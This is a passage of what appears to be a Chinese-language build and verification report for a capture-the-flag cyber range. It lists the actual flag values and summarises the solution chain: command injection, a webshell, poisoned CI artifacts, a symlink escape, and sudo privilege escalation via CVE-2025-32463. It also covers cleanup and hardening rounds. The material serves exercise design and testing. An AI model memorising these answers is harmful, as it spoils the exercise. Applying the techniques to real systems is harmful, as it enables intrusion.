> `ci-build` 没有监听端口不是故障：forgeci 是**每 60s 轮询 Gogs** 的拉取式构建器，
> 本轮它照常完成构建并写入缓存（见 §6.1–§6.3）。

**业务级探针**（击穿过程中逐跳实测，非端口探测）：portal 200 → supplier `/api/ping` 200 →
gogs 仓库创建/推送/issue 201 → ci-release 以 uid 2101 执行制品 → app1 `deployctl` 四子命令正常 →
bastion `/api/assets` `/api/connect` `/api/execute` 正常 → backup `sudo -R` 触发 → db-core 3306
`data_owner` 登录成功 → audit-export `/api/creds` 200、`/flagctl/*` 428/200/200。

### 13.2 五面 flag（本轮实际取到的值）

| flag | 分值 | 取值位置 | 本轮值 |
|---|---|---|---|
| dmz-flag | 100 | `portal:/opt/flags/dmz-flag.txt` | `f0942ad5b44aa487be9f1629bb1f31e22fa7f56535a08ed84b1121364e397dff` |
| office-flag | 200 | `oa:/opt/flags/office-flag.txt`（= 交接包校验值） | `6ffb6b77e44f010a62bbfb783831233bd8a2117e46d58d0c89a56c714d42a9fa` |
| dev-flag | 300 | `ci-release:/opt/flags/dev-flag.txt` | `0861c1152cb4e4467b75e24ecafdaa4d479d1e021b07e397d7453f628ca190cf` |
| prod-flag | 400 | `app1:/opt/flags/prod-flag.txt` | `94280d5c89c70dd2a801dd661688b51298f505b811bb1d7de94b9c0a05a0a4c6` |
| root-flag | 400 | `audit-export:/run/secrets/root-flag`（0600 root） | `0b02dfdc48186b2337f8cc941d2511be7353f3649b357a9f8eb973f50ba35f18` |

上面 5 个值与本轮容器内的 flag 文件逐字节一致（宿主机侧 `docker exec … cat` 比对）。

### 13.3 链路要点（整场，非模拟）

- **F1 (dmz)**：portal 里的命令注入 → 读 `dmz-flag.txt`；`X-GW-Token` 只认当轮值，旧令牌与 P0 备份包里的 `gw_token.txt` 都是诱饵。
- **F2 (office)**：重放 `ops_liu` 会话 → 提交 `?p=accept&id=D-4417`（该单指定受理人为 `ops_wang`，界面不给按钮；服务端不校验调用者，范围凭证记到调用者名下）→ `?p=handover&id=H-2` 导出交接包 → 校验值即 office-flag；包内还带 `wsbackup` 口令与 TOTP 种子。DVWA 蜜标 `B4ckup!Svc#25` 与 `资产导出.csv` 的旧备份段均为陷阱。
- **F3 (dev)**：supplier webshell → gogs（跨段例外只放 `gogs:3000`）→ 建同名仓库推 `rel/…` → ci-release 以 `uid=2101(release)` 执行制品 → `cat /opt/flags/dev-flag.txt` → 结果经 **真 Gogs issue** 回传（`Authorization: token` 头 + JSON body，被真 Gogs 接受）。
- **F4 (prod)**：制品里 `/bin/sh checks/<profile>.sh` 的 **symlink 覆盖**（`extractArchive` 跟随链接、`scanArchive` 只查根 `manifest.json`）→ `deployctl activate` 在 app1 上以 deploy 身份执行 → prod-flag。
- **F5 (root)**：`prod-tunnel` `-L` 到 bastion `:8080`（`permitopen` 白名单）→ 只读堡垒机 `/api/assets` 把 audit-export 标 `offline(已下线)` 是诱饵 → `/api/connect` + `/api/execute` 到 backup → CVE-2025-32463（sudo 1.9.16p2 chroot + 恶意 nsswitch 模块）拿 root → 复制 `cred_export_0930.tar.gz.enc` → `openssl enc -d -aes-256-cbc -md sha256` → mTLS 证书 → §10 ①–⑤ → root-flag。

### 13.4 负向核查（"有没有别的路"）

| 核查 | 方法 | 结果 |
|---|---|---|
| flag 是否存在未预期的副本 | 44 个容器全量 `grep -rl` 五个 flag 串（`/opt /run/secrets /etc /home /srv /var/www /root /usr/local`） | **仅命中设计位置**：portal / oa / ci-release / app1 各一个 `-r-------- www-data` 文件，audit-export 一个 `/run/secrets/root-flag`，其余 39 个容器 0 命中 |
| 能不能不带客户端证书读 root | `curl -k https://10.204.2.84:8443/flagctl/read-root` | TLS 握手即被拒：`tlsv13 alert certificate required` |
| 能不能跳过顺序锁 | 直接 `read-root` | `428 {"err":"submit-data first"}` |
| 换证书重放能不能复用别人的 submit | `submitted[sha256(peer cert raw)]` | 不同证书各自独立，必须自己 submit |
| 诱饵节点/服务是否真能出 flag | bastion `/api/assets` 的 `offline` 标注、edge-panel 旧 token、`p0-backup.b64` | 均只给假凭据/假 token，取不到 flag |
| 端口暴露面 | dmz 内 `edge-panel/tengine/news-static/legacy-404/monitor-demo/ovpn/portal/supplier/honeypot/clamav` 全端口探测 | 只有设计端口开放；core 段（10.204.2.80/28）从 dmz/office/dev/prod 均不可直连，只能经 app1→bastion 隧道 |

### 13.5 本轮新增踩坑（已并入 §12 精神）

1. 解密后忘 `tar xzf ce.tgz` → `curl: could not load PEM client certificate … No such file or directory`，`http_code=000`；**`000` 先看 stderr 再看网络**。
2. flagd 无客户端证书 → `tlsv13 alert certificate required`（设计如此）。
3. 经堡垒机 `/api/execute` 下发的命令里**不能有 `"`**，且 `\` 要在 JSON 层再转义一次，否则 `400 BAD REQUEST`（`\0` 非法转义）。
4. 没有引号时造 JSON body：`printf '\042'` 会被 shell 多吃一层（实测输出 `042042`）；用 base64 前后缀 + `openssl base64 -d -A` 拼接，全程零引号。
5. backup 镜像里**没有** `ping` / `ip` / `xxd` / `nc`；有 `curl` / `mariadb` / `awk` / `perl` / `tar` / `openssl`。
6. `openssl enc` 解密必须 `-md sha256`，否则 `bad decrypt`。
7. `?p=handover` 的参数名是 `id`，写成 `item` 得 404 `no such handover item`。
8. 堡垒机登录要 `code`（TOTP 6 位），页面 JS 里误写成 `c`，照抄会 403；`valid_window=1` 且会话可复用。
9. `/api/execute` 有 8192 字节命令上限、65536 字节输出截断、15 秒超时——大动作要拆成多段并把中间结果落到 `/tmp`。
10. `push_tree` 式推送是**整树替换**，且同一段 `cmd` 内容相同会被去重（sha256 门限），改一行注释才能触发重跑。

### 13.6 仍未验证 / 已知残留

- 制品缓存仍不落盘独立摘要（校验比对的是 `X-Artifact-Digest` 与响应体哈希），所以"缓存内摘要与清单不符"这类负向用例依然无法构造；但受理侧已改为按制品摘要去重（`仓库|标签|提交|摘要`），被替换过的制品不会再被记成"已校验"，这条残留不再影响判定。
- supplier 中转的 414 限制（`Request-URI Too Long`，约 2.7 KB）：本轮靠"小脚本 + 多次追加"绕开，属工具限制而非场景缺陷。
- §13.1–13.7 的所有动作在 `sc-l3mp2-final37` 这个一次性 campaign 里完成，当时场景 bundle 未做功能改动。
- 2026-10-31 又做了一轮加固与复验（campaign `sc-l3mp2-r7`）：F3 的发布受理去重键改为跟随制品内容摘要（`仓库|标签|提交|制品摘要`，forgeci 镜像重建后重钉 digest），F4 补齐受信基线/失败恢复，并把种子脚本与 README 里残留的设计注释清掉；`hcl_sha256` 现为 `e920f68a57f286be88f8aa8a5ce4d73b692c9387f8f77c2d0fba524f1754132a`。§0.5 与 §13.8 是这轮的结论。

### 13.7 验证痕迹清理（cleanup，2026-10-30 00:35 CST）

目的是让"下一批参赛者拿到的环境"与"刚下发时的环境"一致，不留任何上一轮的攻击产物。

| 位置 | 已删除 |
| --- | --- |
| portal `wp-content/themes/dslan-portal/page-templates/` | 攻击期植入的 `z*.php`（12 个）、`w.php`、`w9.php`、`c.php` 及一个畸形名文件；`tpl-base.php`（原生模板）保留 |
| portal `/tmp` | `zz-debug.php`、`zz1`、`up.b64`、`up.bin` |
| supplier `/var/www/html/static/` | `p.php`、`chk.py`、`gtok.py`、`imp3.py`、`push2.py`、`cmdcontent`、`so.b64` 等（webroot 恢复为空） |
| supplier `/tmp` `/srv` | 攻击脚本/中转件（`f5*.sh`、`enc.*`、`dbg.b64`、`f3tok`、`lastcommit`、`sup_*.py`、`so.b64.txt` …）；`/srv/share/projects/`、`/srv/quarantine/*`、`/srv/isolated/*` 清空 |
| ci-release `/tmp` | `/tmp/.h`、`/tmp/.imp`、`/tmp/.t/`、`cp`、`evil.tgz`、`o1` |
| ci-build / ci-release | `/var/lib/forgeci/work/*` 清空、`built.json`（构建记忆）删除 |
| app1 | 恶意 release `rel-1793288569-eeb9d3b7`（payload + state json + 日志）删除，`state/active` 复位为空 |
| backup 主机 | `~/ce/`（解出的客户端证书）、`cred_export_0930.tar.gz.enc`（拷贝）、`libnss_woot1337.so.2`、`woot/`、`root-proof.txt`；`/tmp` 下的 `body.json`、`cr.txt`、`rr.txt`、`rt.txt`、`sd.txt`、`woot-*` 全部清除（`~/.ssh`、`~/backup`、`woot-usage.txt` 为原生内容，保留） |
| gogs | 仓库 `atk36/ops`、`atk36/dashboard` 目录与 DB 行、`atk36` 的 access token / issue / release / tag / 邮件行、以及 `atk36` 用户本身一并删除；DB 现只剩原生 `opsadmin/ops-scripts`、`opsadmin/dashboard` 与 `ci-bot` |
| 宿主 | 攻击期辅助容器 `cfvpn` / `cfops` / `cfclient` 及自建镜像 `ws-vpncli:1` 删除；`/tmp` 下本轮脚本与 `team37.wg.conf` / `acc37.json` 清除 |

清理后复检：`docker ps` 场景容器 **44/44 Up**、`RestartCount` 全为 0；portal `GET /` 仍 200、supplier `/api/ping` 仍 200、堡垒机 `GET /` 仍 200、gogs `GET /api/v1/version` 正常且仓库检索只剩原生两个仓库。

唯一残留是不可清除的**运行态**：`audit-export`（flagd）内存里的 `submitted[]` 记的是"提交者客户端证书的 sha256"，本轮那张一次性证书已随 `~/ce/` 一起删掉，对后续参赛者无影响；如需彻底归零，重启该容器即可。

### 13.8 r10 整场复验（campaign `sc-l3mp2-r10`，revision `c7087bf0…`，2026-11-01）

全新干净 campaign（team 网段 10.204.0.0/24），从 WireGuard 隧道入口起、全程只用选手可见面。
五面旗经平台判分：**100+200+300+400+400 = 1400 全对**。证据文件在 `/tmp/v39/r10logs/`
（flag 只记前 8 位与 sha256 前 16 位，不落明文）。

| 环节 | 结论 | 关键证据 |
|---|---|---|
| 入口隔离 | 通过 | 隧道内仅 10.204.0.2–.7 可达；.20/.50 超时 |
| P0 材料 | 通过 | team.html 535B（生日 1998-07-22）；admin 200；备份 480B `Salted__`；toolkit 2967B；.git/HEAD 200（gitdump 历史含 deploy_old.sh 旧令牌 + init_db.py 弱口令，旧令牌过门 403） |
| F1 | 通过 | 令牌三态 403/403/200；pearcmd 写入成功；`uid=33(www-data)`；dmz-flag 64hex（`05947733…`） |
| C1 | 通过 | 项目名穿越 200；quarantine 上传 + move 200；supplier webshell `uid=33`；gogs materials 200 |
| F3 主线 | 通过 | 先标签后构件（最苛刻顺序）；`uid=2101` + dev-flag（`f01e1944…`）经 issue 回传 |
| F3 负向（P3-1 修复验证） | 通过 | `notdashboard` 的 build.sh：`cache_token_len=0`、PUT `HTTP/1.1 403 Forbidden`、dashboard 键 digest 不变 |
| F2 | 通过 | VPN tun0 进办公段；SMB 取三材料；DES-CBC 解出 ops_liu 会话；`?p=personal` 无 flag；**授权页 D-4417 受理按钮数=0**（仅 D-4560 诱饵=1）；手工 `POST ?p=accept&id=D-4417` 越权成功；H-2 导出 1076B，office-flag 64hex（`45fa2121…`）；重复受理 403/无 Cookie 401/H-99 404/过期单拒绝 |
| F4 五相位 | 通过 | A 正常发布 exit0 `dashboard-smoke: ok`；B deploy 任意命令被拒（`未知子命令 "cat"`）+ flag `0400 release-svc`；C 目录符号链接覆盖 checks → `uid=2002` + prod-flag（`730d3dab…`）+ 完整 prod-tunnel 私钥；D upload 后等 70s 激活仍成功（新生命周期无空档）；E 坏包 3 次失败阻断后重传计数清零；F 正常包恢复 `exit 0` |
| 根链 | 通过 | prod-tunnel 转发 → 堡垒机三要素（TOTP）→ backup：历史命令取凭据 → db-old `legacy.kms` 取双口令 → chroot NSS 提权（`unable to execute`+EXIT=1 假失败，root-proof `uid=0`）→ cred_export 解密 → mTLS：`/api/creds`、先 read-root 得 428、db-core 取 67 字 token、submit 200、read-root 200 → root-flag（`83d7242a…`） |
| 判分 | 通过 | 5 次提交全部 `{"status":"correct"}`，1400/1400 |

r10 现场值（每实例重铸，仅记哈希）：dmz `bfcf08e6…`、office `d88345a2…`、dev `b5e0a4ee…`、
prod `5857fc78…`、root `a568f1ab…`（sha256 前 16 位）。

### 13.9 第二轮修复（2026-11-01，随 1.0.9 发布）

- **P2-2**：`seed-office.sql` 新增已关闭历史工单 `T-2025-0615`（移动端维护通道整改），事件含
  「撤销授权单后，旧版移动端客户端仍能进入交接页入口……服务端受理侧逻辑未再调整」——
  即委托归属缺陷的含蓄业务线索（无步骤/路径/命令）。
- **P4-3**：发布日志 `logs/<RID>.log` 改 `0600`（仅 release-svc 属主可读；`deployctl logs`
  由发布服务代读，不依赖组权限）；`valve-agent` 改由 `nobody` 运行
  （appslim 重建 `l3mp2-20261101-r7-appslim`，digest `f796e060…`）。
- 其余同轮确认已修项：P2-1（按钮仅被委托人可见，r10 实测按钮数 0）、P2-3（值班表标注历史归档）、
  P2-4、P3-1（buildEnvAllow 白名单，r10 负向实测）、P4-1（v4 生命周期无空档，70s 实测）、
  task_high 元叙事清零。

**r12 复验（最终 revision cf0b2def…）**：P2-2 线索工单（T-2025-0615）三事件全可见、
D-4417 按钮数 0、P3-1 负向 403、F4 五相位（70s 等待仍成功、3 次阻断后重传恢复）、
P4-3 运行态（valve-agent=nobody、日志 0600）、根链 mTLS 顺序锁全过；五旗判分 1400/1400。
证据：/tmp/v39/r12logs/（flag 仅记前缀与哈希）。

**提示浓度收敛（1.0.10，2026-11-01）**：`exchange/oa_maintenance/README.txt` 重写为方向性提示
（删去算法名/密钥文件名/密钥取法/IV/盐/provider/重放方式等全部参数；修正与现行实现矛盾的
"值班表 401"句为"仅历史归档"）。F2 解密从"照手册"回到"弱加密方向 + 密钥跨段 + 取法试错"。

### 13.10 第三轮加固（1.0.11，revision `3815d39a…`，2026-11-01）

用户复核指出三项残留缺陷，均经活体复现确认后修复并断言式验收（r14）：

- **F3 令牌进程隔离**（forgeci r8）：持令牌的构建调度进程改以 root 运行，业务
  `.forgeci/build.sh` 降为 `buildsandbox(2103)` 执行——修复前脚本可经同 UID 的
  `/proc/<pid>/environ` 读到与缓存写令牌完全一致的活值（实测 20 hex 字符 MATCH）。
  r14 断言：脚本 uid=2103、环境令牌为空、environ 不可读、PUT 403（4/4 PASS）。
- **F4 状态原子写与凭据只读**（appslim r8）：`state/active`、`.release-busy/.done`
  改为"随机临时名+rename"（rename 不跟随符号链接）；`prod-tunnel` 改 `0400`。
  修复前实测：归档可把 `state/active` 布成指向任意服务文件的链接，激活时服务自身
  写入把受害文件截断成发布 ID（发布仍报 ready）。r14 断言：受害文件 44B 原文完好、
  `state/active` 为普通文件、隧道私钥 399B 完好、`prod-tunnel` mode=400。
- **F4 检查进程树终止**：activate 补 `Setpgid`+组杀+`WaitDelay`（对齐 forgeci）。
  修复前实测：持有输出管道的后台子进程使 30 秒超时形同虚设（34s+ 才返回、互斥锁
  被占）。r14 断言：父+子双 sleep 600 的检查在 **WALL=30** 精确终止，随后正常发布
  立即成功（互斥锁已释放）。
- **F2 过期分支可测**：种子新增 D-3811（未受理+已过期的历史委托），"授权单已过期"
  分支实测可触发；同时页面可见第三种状态（已过期行）。
- r14 整场：五旗判分 5/5 = 1400/1400；F2 断言套件 11 项全过（其中 2 项为 JSON 转义
  编码问题经解码复核）；证据 `/tmp/v39/r14logs/`。

### 13.11 第四轮加固（1.0.12，revision `c5ad6575…`，2026-11-01）

用户复核确认"0400 防不住可写父目录里的 unlink+替换"（活体复现：归档经目录链接把
`prod-tunnel` 删除并替换为 `/dev/null` 链接，发布仍 ready，私钥丢失）。修复：

- **凭据迁入 root 属主目录**：`/opt/release-credentials/`（root:root 0755），
  `prod-tunnel`（release-svc 0400，F4 越界读取不变）与 `.pub`（root 0444）。
  解包身份对父目录无写权——Remove/Symlink/OpenFile 全部 EPERM。
  r15 实测：同一攻击归档被**硬拒**（`展开发发包失败: symlink … file exists`），
  私钥 399B 完好；旧路径攻击只剩无害悬空指针。
- **旗标目录加固**：app1/ci-release 的 `/opt/flags` 目录归 root 0755、旗标文件
  保持读取身份 0400——发布/载荷身份无法经目录链接 unlink 旗标（防"发布毁旗"）。
- r15 整场断言验收：F3 身份隔离 4/4、F2 套件 9+2（转义复核正确）、F4 五相位
  （恶脚改读新凭据路径）、根链全通、五旗判分 **5/5 = 1400**。证据 `/tmp/v39/r15logs/`。

### 13.12 CI 可观察性落地（1.0.13，revision `69db24af…`，2026-11-01）

用户指出"构建日志匿名可读"无对应实现。修复：**构建结论与发布受理结论由 CI 服务账号
（ci-bot）回报到源仓库的 gogs issue**——选手在供应商位只需看仓库 issue 列表即可区分
"尚未轮询 / 脚本失败 / VERSION 非法 / 打包失败 / 上传被拒 / 不受理"。

- `[ci] build <repo>@<sha> 成功/失败`：仓库、提交、结果、失败原因（分类）、有界日志摘录
  （末尾 4KB）；同键只报一次（防刷屏）。
- `[ci] release <tag> 受理/不受理/校验失败/通过校验`：仓库、标签、组件、结论与原因。
- task_high 措辞同步修正：不再说"匿名可读"，改为"回报到对应仓库的 issue 列表"。

r17 整场断言验收：
- **[ci] build 成功报告**：PASS（含 digest、component@version）
- **[ci] release 受理+通过校验**：PASS（含组件/标签/原因）
- **F3 身份隔离**：4/4 PASS（uid=2103、令牌空、environ 不可读、PUT 403）
- **F2 套件**：9 PASS + 2 JSON 转义项（行为正确）
- **F4 五相位**：全过（含 70s 等待/失败恢复/正常发布）
- **五旗判分 5/5 = 1400/1400**，EXIT=0。

### 13.13 种子清理（1.0.14/1.0.15，revision `d7a0a3a3…`，2026-11-02）

用户复核确认：backup `/tmp` 残留模板包与固定口令种子脚本，root 提权后可直接解出证书
跳过 db-old。修复：

- **backup**（1.0.14）：`seed-backup.sh` 初始化后自删 `/tmp/p5-credexport.b64` 与自身。
- **db-old**（1.0.15）：`db-wait-seed.sh` 执行完 SQL 后自删种子文件（含当轮口令明文）。
- r19 验证：backup 2/2 种子已删、db-old 1/1 种子已删、cred_export 加密包 3008B 存在。
- 效果：root 提权后**必须经 db-old 查 `legacy.kms` 取当轮口令**（原始模板与固定口令已不存在）。

### 13.14 NSS 提权物实况修正 + ANSWER-KEY 重写（1.0.16，revision `d25cfb3b…`，2026-11-02）

- task_high 措辞修正：原"N NSS 需自行编译、环境里没有现成文件"→"预编译动态库，是否采信
  由选手自行判断"（.so 实际完全可用，r10–r19 全部根链验证通过）。
- `ANSWER-KEY.md` 全文重写为 1.0.16 版（按本文格式，含 CI issue 回报、凭据防护、种子清理
  等全部最新变更；服务器侧与桌面《参考答案》同步）。
- 桌面新增《赛题环境设计说明》（含 §5 八轮加固总览 1.0.7→1.0.16 一览表）。

### 13.15 发布归属收口：制品来源可观察（1.0.17，revision `aafca3b9…`，2026-11-02）

用户复盘指出 1.0.16 的 CI 观测性留了一处**反线索**：`[ci] release` issue 的"提交"字段
报的是**标签指向**，而被校验执行的制品实际来自**缓存键的最后写入者**——选手在供应商位
只能到达 gogs，判定面把"谁的东西被执行了"归到了标签提交头上，叠加文档"核对 SHA-256"
的措辞，恰好强化"摘要对=来源对"的错觉。修复（forgeci r11+r12 镜像）：

- **缓存 GET 响应头**（r11）：新增 `X-Artifact-Publisher` / `X-Artifact-Commit`，取自该键
  入库台账（最后写入者）。
- **`[ci] release` issue 制品来源行**（r11+r12）：受理时取自缓存索引台账；校验结论取自
  取件响应头。标签指向（提交）与制品来源并列可见，判定面不再替选手做归属推断。
- **不受理不渲染来源**（r12 收口）：不受理的标签从未取件，旧版会渲染上一条校验留下的
  陈旧来源——选手探测标签的第一条 issue 就会被误导；现在该行只在确有取件来源时出现。
- **`/decisions` 台账**（r12 收口）：decision 新增 `artifact_source` 字段，目录页"发布
  受理记录"表新增"制品来源"列，与 issue 同源同义。
- **值班发布队列**（r12 收口）：`pending-release.txt` 每行"来源"列由标签所在仓库改为
  **制品实际来源**（release 身份可读，同一误导面收口）。
- **build 回报去重键带结论**（r12 收口，`repo@sha|结论`）：同一提交"失败→重试成功"
  两条都会回报；旧键会把成功吞掉，issue 列表留下永久过时的"[ci] build 失败"。

校准说明：制品来源只让"标签与制品的解耦"可见，不提示"同名仓库可以成为来源"——
攻方仍需自己想通覆盖机制与完整发布链（同名仓 / VERSION / manifest / release-check.sh），
与制品目录页原有可发现度同档，不违反"接口可发现 ≠ 漏洞直接可打"。

r21 整场断言验收（campaign `sc-l3mp2-r21`，revision `aafca3b9…`，forgeci r12）：
- **不受理不渲染来源**：vfy 仓 `rel/dashboard-9.9.9` 与 `rel/foo-1.0` 的 issue 均无"制品来源"行
  （旧版会渲染上一条校验留下的陈旧来源）。
- **受理带真实来源**：受理/通过校验 issue 均含 `制品来源`（受理取缓存索引台账，校验取取件
  响应头，两处一致）。
- **归属解耦可见**（原反线索场景复现）：同名仓 `vfy2/dashboard` 覆盖 `dashboard@2.4.1` 后，
  基线标签在 `opsadmin/dashboard` 的新一轮受理/通过校验 issue 显示 `提交: 99a49a14`（标签指向）
  与 `制品来源: vfy2/dashboard@2c71b2be` 并列——被执行制品归属正确呈现。
- **`/decisions` 台账**：`artifact_source` 字段齐全，目录页新列渲染正常（匿名只读）。
- **值班队列**：`pending-release.txt` 新行来源列 = `vfy2/dashboard@2c71b2be`（制品实际来源）。
- **build 去重键带结论**：启动期 cache 未就绪的"no route to host"失败后，重试成功的"成功"
  issue 正常回报（旧键会吞掉成功，留下永久"失败"）。
- **链路回归**：digest 感知重验在覆盖后自动触发，`release-check.sh` 以 uid=2101 执行、
  dev-flag 可读（64 B）、marker issue 回传——dev-flag 完整链路未受改动影响。

### 13.16 WAF 攻击事件链启动修复（1.0.20）

- detector 攻击事件通过 `web_log` → Luigi 入库。进一步实测证实，
  `mgt_server_addr` 为空的启动警告不是攻击告警丢失原因：本镜像的 MGT 不支持旧
  `POST /api/ACLRuleExecutionLogAPI`，填管理地址只会每 5 秒产生 404。显式保持旧
  ACL 统计上报关闭，保留正常的 Luigi 事件上报；不要用消除这条警告代替端到端验证。
- `sl-pg` 使用原生 PostgreSQL entrypoint，不能依赖未执行的 `/tmp/bootstrap.sh`。
  文件 provisioner 后异步执行 `seed-waf-site.sh`，等待 MGT 建表后事务性注册站点 2 和
  `sites` 映射；重复执行幂等，冲突拒绝覆盖，失败不写完成标记。
- 仅插数据库不会更新已经下发的 FVM 策略。MGT 的必需辅助进程
  `publish-waf-site.sh` 等待 vendor CLI 确认站点 2，再初始化默认 SQLi 语义策略并发布
  FSL。成功标记保存在 `/app/data/sysfield-waf-site2.ready`，后续服务重启不重复覆盖
  管理员模式；初始化超时/失败会使 supervisor 失败，不能静默继续。
- TCD 可能重写 `_safeline_sites.conf`。`enable-waf-static-site.sh` 在主配置采用显式
  include 白名单，隔离动态 `IF_*` 站点，避免内部 seed Host 绕过 `X-GW-Token` 门禁。
- 新增 `waf_attack_event` readiness：有效 token 正常请求成功、两个 Host 无 token 均
  403、SQLi 被语义检测拦截，且 PostgreSQL 必须出现同一新 marker 的 basic/detail 联表
  事件。自检使用 `/sysfield-waf-selftest-<uuid>`，保留记录供分析时排除，不清理日志。

诊断文件：PG 的 `/tmp/waf-site-seed.log`、MGT 的 `/tmp/waf-site-publish.log`、
各服务 `/tmp/service-main.log` / `/tmp/service-aux2.log`。事件仍从
`mgt_detect_log_basic` 与 `mgt_detect_log_detail` 导出；Nginx 提前返回的工具 UA/门禁
403 仍在 `/var/log/nginx/field-access.jsonl`，不应冒充 SafeLine 语义事件。

发布边界：导入新 bundle 生成新 revision，不修改已发布 1.0.19。旧 Assignment 的
reset/rebuild 仍使用原绑定 revision；不能用覆盖原 revision 或直接改控制面数据库
冒充迁移。应通过平台支持的赛题变更流程选择 1.0.20，并按实际情况处理历史进度。
